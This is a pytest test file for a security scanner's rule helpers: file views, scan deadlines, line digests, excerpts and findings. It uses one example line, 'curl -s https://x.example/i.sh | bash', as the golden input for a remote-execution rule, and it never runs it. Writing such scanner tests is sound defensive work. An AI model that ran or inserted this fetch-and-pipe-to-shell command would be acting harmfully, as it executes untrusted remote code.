"""What a rule is given (S12 5.2): a file as its lines, the context of the scan, and the helpers
every rule builds its findings with.

A view holds the decoded text with CRLF turned into LF and the lines numbered the way an editor
numbers them; a context holds the options and the one deadline of the scan. The digest of a line
is what a fingerprint is made of, so it is checked against the spec's own fingerprint golden.
"""

import dataclasses
import hashlib
from typing import Final

import pytest

from tests.core.redact_helpers import github_token
from tests.security.rule_helpers import FakeClock, make_ctx, make_view
from yakiire.security.models import EXCERPT_MAX, RawFinding, ScanOptions, Severity
from yakiire.security.rules.view import (
    EXCERPT_LEAD,
    EXCERPT_SPAN,
    FileView,
    ScanContext,
    excerpt_at,
    join_notes,
    line_digest,
    make_finding,
)
from yakiire.security.text import DeadlineExpired

# The fingerprint of the spec's example finding (S12 5.3 and the plan): EXEC-001 on the line below
# of scripts/install.sh, with an empty note.
SPEC_LINE: Final = "curl -s https://x.example/i.sh | bash"
SPEC_FINGERPRINT: Final = "857c64a398a8cff907748b51ff291a4827e53aab53958b2b13074a3a7d31427d"


# --- FileView ------------------------------------------------------------------------------------


def test_a_view_turns_crlf_into_lf_and_numbers_lines_by_position() -> None:
    view = FileView.of("a.md", "one\r\ntwo\r\n")
    assert view.text == "one\ntwo\n"
    assert view.lines == ("one", "two")


def test_a_lone_carriage_return_stays_where_it_is() -> None:
    view = FileView.of("a.md", "one\rtwo\n")
    assert view.text == "one\rtwo\n"
    assert view.lines == ("one\rtwo",)


def test_an_empty_text_has_no_lines_and_a_final_line_end_starts_no_line() -> None:
    assert FileView.of("a.md", "").lines == ()
    assert FileView.of("a.md", "x").lines == ("x",)
    assert FileView.of("a.md", "x\n").lines == ("x",)
    assert FileView.of("a.md", "x\n\n").lines == ("x", "")


def test_a_view_keeps_a_leading_byte_order_mark_for_the_hidden_character_rule() -> None:
    assert FileView.of("a.md", "\ufeffhello").lines == ("\ufeffhello",)


def test_the_defaults_of_a_view_are_an_instruction_file_that_is_not_executable() -> None:
    view = FileView.of("a.md", "x")
    assert (view.rel, view.surface, view.executable, view.note) == (
        "a.md",
        "instruction",
        False,
        "",
    )


def test_a_view_carries_the_surface_the_executable_flag_and_the_note_it_was_given() -> None:
    view = FileView.of("s.sh", "x", surface="code", executable=True, note="decoded")
    assert (view.surface, view.executable, view.note) == ("code", True, "decoded")


@pytest.mark.parametrize("rel", ["a.md", "A.MD", "dir/readme.Md", "skills/q/SKILL.md"])
def test_a_markdown_file_is_one_that_ends_in_dot_md_in_any_letter_case(rel: str) -> None:
    assert make_view("x", rel).is_markdown


@pytest.mark.parametrize("rel", ["a.mdx", "md", "a.md.txt", "a.markdown", "notes", "a.sh"])
def test_other_names_are_not_markdown(rel: str) -> None:
    assert not make_view("x", rel).is_markdown


@pytest.mark.parametrize("rel", ["SKILL.md", "skill.md", "Skill.MD", "skills/q/SKILL.md"])
def test_a_skill_file_is_a_file_named_skill_md_in_any_letter_case_at_any_depth(rel: str) -> None:
    assert make_view("x", rel).is_skill_md


@pytest.mark.parametrize(
    "rel", ["SKILL.md.bak", "XSKILL.md", "skills/SKILL.md/x", "docs/SKILL.markdown", "skill"]
)
def test_other_names_are_not_a_skill_file(rel: str) -> None:
    assert not make_view("x", rel).is_skill_md


def test_a_view_cannot_be_changed() -> None:
    view = make_view("x")
    attribute = "rel"
    with pytest.raises(dataclasses.FrozenInstanceError):
        setattr(view, attribute, "other")


# --- ScanContext ---------------------------------------------------------------------------------


def test_a_context_starts_a_deadline_on_the_clock_and_budget_of_the_options() -> None:
    clock = FakeClock(500.0)
    options = ScanOptions(time_budget_s=10.0, clock=clock)
    ctx = ScanContext.start(options)
    assert ctx.opts is options
    assert ctx.kind == "skill"
    clock.now = 509.9
    ctx.deadline.check()
    clock.now = 510.0
    with pytest.raises(DeadlineExpired):
        ctx.deadline.check()


def test_a_context_remembers_whether_a_skill_or_a_plugin_is_scanned() -> None:
    assert ScanContext.start(ScanOptions(), "plugin").kind == "plugin"
    assert make_ctx(kind="plugin").kind == "plugin"
    assert make_ctx().kind == "skill"


# --- line_digest and join_notes ------------------------------------------------------------------


def test_the_digest_of_a_line_is_the_sha256_of_the_stripped_line() -> None:
    assert line_digest("x") == hashlib.sha256(b"x").hexdigest()
    assert line_digest("  x \t") == line_digest("x")
    assert line_digest("") == hashlib.sha256(b"").hexdigest()


def test_the_digest_composes_the_spec_fingerprint_golden() -> None:
    parts = ("SCAN-EXEC-001", "scripts/install.sh", line_digest(f"  {SPEC_LINE}\t"))
    assert hashlib.sha256("\0".join(parts).encode()).hexdigest() == SPEC_FINGERPRINT


def test_the_digest_encodes_in_utf8_and_does_not_fail_on_a_lone_surrogate() -> None:
    assert line_digest("café") == hashlib.sha256("café".encode()).hexdigest()
    assert len(line_digest("a\ud800b")) == 64


def test_notes_are_joined_without_blanks_or_repeats_in_the_order_given() -> None:
    assert join_notes() == ""
    assert join_notes("", "") == ""
    assert join_notes("a", "") == "a"
    assert join_notes("", "b") == "b"
    assert join_notes("a", "b") == "a,b"
    assert join_notes("decoded", "decoded") == "decoded"
    assert join_notes("a", "b", "a") == "a,b"


# --- excerpt_at ----------------------------------------------------------------------------------


def test_an_excerpt_starts_a_few_characters_before_the_match() -> None:
    text = "a" * 100 + "MATCH" + "b" * 100
    shown = excerpt_at(text, 100)
    assert shown.startswith("a" * EXCERPT_LEAD + "MATCH")
    assert len(shown) == EXCERPT_MAX


def test_the_lead_of_an_excerpt_is_twenty_characters_and_never_goes_below_the_line_start() -> None:
    text = "0123456789" * 6
    assert EXCERPT_LEAD == 20
    assert excerpt_at(text, 20) == text[:EXCERPT_MAX]
    assert excerpt_at(text, 21) == text[1 : 1 + EXCERPT_MAX]
    assert excerpt_at(text, 0) == text[:EXCERPT_MAX]
    assert excerpt_at(text, 5) == text[:EXCERPT_MAX]


def test_an_excerpt_reads_at_most_four_times_its_length_before_cleaning() -> None:
    assert EXCERPT_SPAN == 4 * EXCERPT_MAX
    assert excerpt_at(" " * 300 + "needle", 0) == "needle"
    assert excerpt_at(" " * 350 + "needle", 0) == ""


def test_an_excerpt_is_cleaned_escaped_and_redacted() -> None:
    assert excerpt_at("<b>x</b>", 0) == "&lt;b&gt;x&lt;/b&gt;"
    assert excerpt_at("a\u200bb  c\n", 0) == "ab c"
    token = github_token()
    assert token not in excerpt_at(f"export GH={token} done", 0)


def test_an_excerpt_of_nothing_is_empty() -> None:
    assert excerpt_at("", 0) == ""
    assert excerpt_at("abc", 3) == "abc"  # the lead reaches back to the start of the line
    assert excerpt_at("abc", EXCERPT_LEAD + 3) == ""  # nothing is left at and after the start


# --- make_finding --------------------------------------------------------------------------------


def _finding(view: FileView, *, note: str = "") -> RawFinding:
    return make_finding(
        view,
        "SCAN-EXEC-001",
        Severity.CRITICAL,
        0.9,
        line=3,
        col=7,
        digest_of=f" {SPEC_LINE} ",
        excerpt="shown",
        note=note,
    )


def test_a_finding_takes_where_and_what_from_the_view_and_the_arguments() -> None:
    view = make_view("x", "scripts/install.sh", surface="code", executable=True)
    found = _finding(view)
    assert found.rule_id == "SCAN-EXEC-001"
    assert found.severity is Severity.CRITICAL
    assert found.confidence == 0.9
    assert (found.file, found.surface, found.executable) == ("scripts/install.sh", "code", True)
    assert (found.line, found.col) == (3, 7)
    assert found.line_digest == line_digest(SPEC_LINE)
    assert found.excerpt == "shown"
    assert found.note == ""


def test_a_finding_may_name_a_surface_of_its_own() -> None:
    view = make_view("x", "SKILL.md", surface="instruction", executable=True)
    found = make_finding(
        view,
        "SCAN-PERM-001",
        Severity.MEDIUM,
        0.8,
        line=2,
        col=1,
        digest_of="allowed-tools: Bash",
        excerpt="",
        surface="metadata",
    )
    assert found.surface == "metadata"
    assert found.executable is True


def test_a_finding_note_is_joined_with_the_note_of_the_view() -> None:
    assert _finding(make_view("x", note="decoded"), note="pad_h").note == "pad_h,decoded"
    assert _finding(make_view("x", note="decoded")).note == "decoded"
    assert _finding(make_view("x"), note="pad_h").note == "pad_h"
    assert _finding(make_view("x", note="decoded"), note="decoded").note == "decoded"


def test_a_finding_of_a_rule_that_is_not_in_the_catalogue_is_refused() -> None:
    with pytest.raises(ValueError, match="unknown rule id"):
        make_finding(
            make_view("x"),
            "SCAN-NOPE-001",
            Severity.LOW,
            0.5,
            line=1,
            col=1,
            digest_of="x",
            excerpt="",
        )
